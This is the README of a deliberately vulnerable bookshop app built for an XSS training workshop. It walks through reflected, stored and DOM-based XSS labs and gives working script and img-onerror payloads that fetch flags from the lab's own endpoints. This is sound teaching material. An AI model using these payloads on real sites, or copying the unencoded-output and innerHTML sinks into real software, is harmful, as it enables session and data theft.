# Paper & Quill — SecuriNets XSS Labs

A deliberately vulnerable, isolated bookshop application for a controlled SecuriNets workshop. It contains three exercises:

- **Lab 01 — Reflected XSS:** `/search?q=` is reflected into an HTML heading without output encoding.
- **Lab 02 — Stored XSS:** notes submitted on `/community` are stored server-side and rendered as HTML on later visits.
- **Lab 03 — DOM-based XSS:** the `/book-club` page reads `location.hash` in browser-side JavaScript and inserts the value into `innerHTML`.

## Run locally

Requirements: Node.js 20+

```bash
npm install
SESSION_SECRET="replace-this-with-a-long-random-secret" npm start
```

Open http://localhost:3000.

## Lab 01 — Reflected XSS

Go to **Search the shelves** and submit a normal search term. Notice that it is reflected in the results heading. Test with:

```html
<script>alert(document.domain)</script>
```

Flag retrieval payload:

```html
<script>
fetch('/challenge/flag', {
  method: 'POST',
  headers: { 'X-Lab-Token': window.__LAB_TOKEN }
})
.then(r => r.text())
.then(flag => alert(flag));
</script>
```

## Lab 02 — Stored XSS

Go to `/community`. Submit an ordinary reader note and refresh to observe persistence. Then submit:

```html
<script>alert('Stored XSS on ' + document.domain)</script>
```

The saved note is rendered again when the reading room loads, causing the script to execute.

Flag retrieval payload:

```html
<script>
fetch('/challenge/stored/flag', {
  method: 'POST',
  headers: { 'X-Lab-Token': window.__LAB_TOKEN }
})
.then(r => r.text())
.then(flag => alert(flag));
</script>
```

## Lab 03 — DOM-based XSS

Go to `/book-club`. The page offers a quote-preview form. Enter an ordinary quote and select **Preview my quote**. Notice that the URL fragment changes to contain the quote, and the preview updates without a new server request.

The client-side code reads the fragment using `window.location.hash` and inserts it into the preview using `innerHTML`. That is the DOM-XSS source-to-sink path. Test JavaScript execution with this quote:

```html
<img src=x onerror="alert(document.domain)">
```

The image fails to load and its `onerror` handler executes in the bookstore origin. The payload uses an image event handler because script elements inserted through `innerHTML` do not execute in modern browsers.

Flag retrieval payload:

```html
<img src=x onerror="fetch('/challenge/dom/flag',{method:'POST',headers:{'X-Lab-Token':window.__LAB_TOKEN}}).then(r=>r.text()).then(alert)">
```

Paste this into the quote field and select **Preview my quote**. The browser stores the value in the URL fragment, reads it back, parses it as HTML in the DOM, and executes the event handler. The handler makes a same-origin request for the DOM-XSS flag.

You can also test a shareable URL by placing the URL-encoded payload after `#quote=`. The fragment is not sent to the server in the HTTP request; the browser-side JavaScript reads it locally.

## Flag endpoints and challenge mechanics

Each lab has a separate flag endpoint. Ordinary direct `GET` navigation is rejected; the intended exercise uses a same-origin `POST` with the page's per-session `window.__LAB_TOKEN`. The relevant page must first be opened in that session.

These are workshop mechanics, not robust anti-cheat boundaries: a participant who can inspect browser state in DevTools can recover the token and reproduce the request without exploiting XSS. Do not represent this as proof that the flag can only be obtained through XSS.

## Railway deployment

1. Push this project to the GitHub repository connected to Railway.
2. Railway detects the Dockerfile and builds the service.
3. Set `SESSION_SECRET` to a long random value.
4. For stored-note persistence across deploys, attach a Railway Volume mounted at `/data` and set `DATA_DIR=/data`.
5. In Settings → Networking, generate a public domain.
6. Test the public domain and `/health`.

## Safety notes

- This application intentionally contains reflected, stored, and DOM-based XSS sinks. Do not reuse these patterns in production.
- Use only in an isolated training environment. Do not connect real accounts, production services, customer data, or credentials.
- The challenge token is intentionally available to same-origin JavaScript to demonstrate flag retrieval. It is not an anti-cheat boundary.
- The default Express session store is in-memory and is appropriate only for a small single-replica workshop demonstration.
- Reader notes use a simple JSON file, not a production database.
